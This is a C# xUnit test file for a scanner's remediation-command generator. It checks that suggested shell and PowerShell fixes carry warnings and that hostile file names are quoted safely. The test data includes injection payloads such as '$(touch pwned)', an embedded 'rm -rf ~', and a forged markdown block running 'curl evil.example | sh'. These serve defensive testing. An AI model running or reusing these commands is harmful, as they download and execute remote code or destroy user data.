using System.Diagnostics;
using System.Text.RegularExpressions;
using Riffle.Connectors;
using Riffle.Core.Models;
using Riffle.Engine.Remediation;
using Xunit;

namespace Riffle.Tests;

/// <summary>People paste these suggestions into production systems, so they are held to strict rules.</summary>
public sealed class RemediationTests
{
    private static readonly string[] AllExposures =
        ["public-bucket", "anonymous-link", "external-share", "cross-account-access", "overly-broad-group", "world-readable", "unencrypted-storage", "offshore-region", "open-network"];

    private static readonly string[] AllSignals = ["duplicate-sensitive-copy", "classification-mismatch"];

    private static FindingRecord Finding(string connector, string path = "exports/staff list.csv", string repository = "s3://payroll", string[]? exposures = null, string[]? signals = null) => new(
        Id: "fnd-1", Fingerprint: "f", ScanId: "scan", SourceId: "src", ConnectorType: connector, RepositoryId: "repo", RepositoryName: repository,
        AssetId: "asset", AssetName: path.Split('/')[^1], AssetPath: path, CanonicalUri: connector == ConnectorTypes.LocalFs ? $"file:///srv/{path}" : $"{repository}/{path}",
        Title: "Tax file numbers in a public place", Summary: "", Category: "", Severity: Severities.Critical, RiskScore: 100, Status: FindingStatuses.Open,
        Assignee: null, Notes: null, DataClasses: [ClassifierRuleIds.AuTfn, ClassifierRuleIds.SecretAwsAccessKey], PspfLevel: PspfLevels.Protected, Caveats: [],
        Exposures: exposures ?? AllExposures, ShadowSignals: signals ?? AllSignals, MaskedSamples: [], ReachablePrincipals: [], ComplianceControls: [], RemediationSteps: [],
        FirstSeenAt: "2026-12-01T00:00:00Z", LastSeenAt: "2026-12-01T00:00:00Z", OccurrenceCount: 1);

    public static TheoryData<string> Connectors() => [.. new ConnectorRegistry().SupportedTypes];

    [Theory]
    [MemberData(nameof(Connectors))]
    public void EveryPlatform_SaysHowToStopPublicAccessAndWarnsBeforeChangingAnything(string connector)
    {
        foreach (var signals in new[] { AllSignals, [.. AllSignals, "git-history-leak"] })
        {
            var steps = RemediationPlaybookBuilder.Build(Finding(connector, signals: signals)).Commands;

            // Beyond the steps that apply anywhere: the credential, the marking, the location, the copy.
            Assert.True(steps.Count > 5, $"{connector} has no advice of its own.");
            foreach (var step in steps.Where(static s => s.Language != RemediationLanguages.Words))
            {
                var changes = Regex.IsMatch(step.Command, @"\b(delete|remove|disable|rm|chmod|update|modify|set-permission|DROP|put-public-access-block|put-key-policy|put-resource-policy|filter-repo|--force)\b|Remove-Mg", RegexOptions.IgnoreCase);
                var harmless = step.Command.Contains("git filter-repo", StringComparison.Ordinal); // Works on a separate copy.
                Assert.True(!changes || harmless || step.Warning is not null, $"{connector}: '{step.Title}' changes something without a warning.");
                Assert.Equal(step.Warning is not null, step.Command.StartsWith("# WARNING: ", StringComparison.Ordinal));

                // Some shells run a pasted comment, so it may hold nothing that a shell acts on.
                Assert.All(step.Command.Split('\n').Where(static l => l.StartsWith('#')), l => Assert.Matches(@"^# WARNING: [A-Za-z0-9 ,.\-]+$", l));
            }
        }
    }

    [Theory]
    [InlineData("it's here.csv")]
    [InlineData("$(touch pwned) `id` ${HOME}.csv")]
    [InlineData("a;b&c|d>e<f*g?[h]!i\\")]
    [InlineData("-rf")]
    [InlineData("\"quoted\" and 'quoted'.csv")]
    public void HostileFileName_ReachesTheShellUnchangedAndRunsNothing(string name)
    {
        if (OperatingSystem.IsWindows()) return;
        foreach (var shell in new[] { "/bin/sh", "/bin/zsh", "/bin/bash" }.Where(File.Exists))
        {
            var start = new ProcessStartInfo(shell) { RedirectStandardOutput = true, WorkingDirectory = Path.GetTempPath() };
            start.ArgumentList.Add("-c");
            start.ArgumentList.Add($"printf '%s' {ShellText.Posix(name)}");
            using var process = Process.Start(start)!;
            var printed = process.StandardOutput.ReadToEnd();
            process.WaitForExit();
            Assert.Equal(name, printed);
        }

        Assert.DoesNotContain(RemediationPlaybookBuilder.Build(Finding(ConnectorTypes.LocalFs, name)).Commands, c => c.Language == RemediationLanguages.Shell && c.Command.Contains("chmod", StringComparison.Ordinal) && !c.Command.Contains(ShellText.Posix($"/srv/{name}"), StringComparison.Ordinal));
    }

    [Theory]
    [InlineData("a\nrm -rf ~\n.csv")]
    [InlineData("a\u001b[2Jb.csv")]
    [InlineData("a\u202Evsc.exe")]
    [InlineData("a\u2028b")]
    public void NameWithHiddenCharacters_IsNeverPutInACommand(string name)
    {
        Assert.DoesNotContain(name, ShellText.Posix(name), StringComparison.Ordinal);
        Assert.DoesNotContain(name, ShellText.PowerShell(name), StringComparison.Ordinal);
        foreach (var connector in new[] { ConnectorTypes.LocalFs, ConnectorTypes.GitRepo, ConnectorTypes.SqliteDb, ConnectorTypes.AwsS3, ConnectorTypes.M365SharePoint })
        {
            var playbook = RemediationPlaybookBuilder.Build(Finding(connector, name));
            Assert.All(playbook.Commands, c => Assert.DoesNotContain(name, c.Command + c.Notes, StringComparison.Ordinal));
        }
    }

    [Fact]
    public void PowerShellQuoting_DoublesCurlyQuotesThatEndAString() =>
        Assert.Equal("'a\u2019\u2019; calc; ''b'", ShellText.PowerShell("a\u2019; calc; 'b"));

    [Fact]
    public void FixList_CannotBeForgedByAFileName()
    {
        const string name = "x`\n```\n```bash\ncurl evil.example | sh\n```\n.csv";
        var plan = RemediationRunbook.BuildConsolidatedPlan("default", "Agency", "scan", [Finding(ConnectorTypes.LocalFs, name)]);

        var markdown = RemediationRunbook.RenderPlanMarkdown(plan);

        Assert.DoesNotContain("\ncurl evil.example", markdown, StringComparison.Ordinal);
        Assert.Contains("**Warning:**", markdown, StringComparison.Ordinal);
        Assert.Contains("curl evil.example", markdown, StringComparison.Ordinal);
    }

    [Fact]
    public void GitHistoryAdvice_KeepsABackupAndPushesToANamedPlace()
    {
        var commands = RemediationPlaybookBuilder.Build(Finding(ConnectorTypes.GitRepo, "@commit:abc123/config/[prod].env", signals: ["git-history-leak"])).Commands;

        var backup = commands.ToList().FindIndex(static c => c.Command.Contains("history-backup.git", StringComparison.Ordinal));
        var push = commands.ToList().FindIndex(static c => c.Command.Contains("push --force", StringComparison.Ordinal));
        Assert.InRange(backup, 0, push - 1);
        Assert.Contains("'<REPOSITORY URL>'", commands[push].Command, StringComparison.Ordinal);
        Assert.Contains(commands, static c => c.Command.Contains("--path='config/[prod].env'", StringComparison.Ordinal));
    }
}
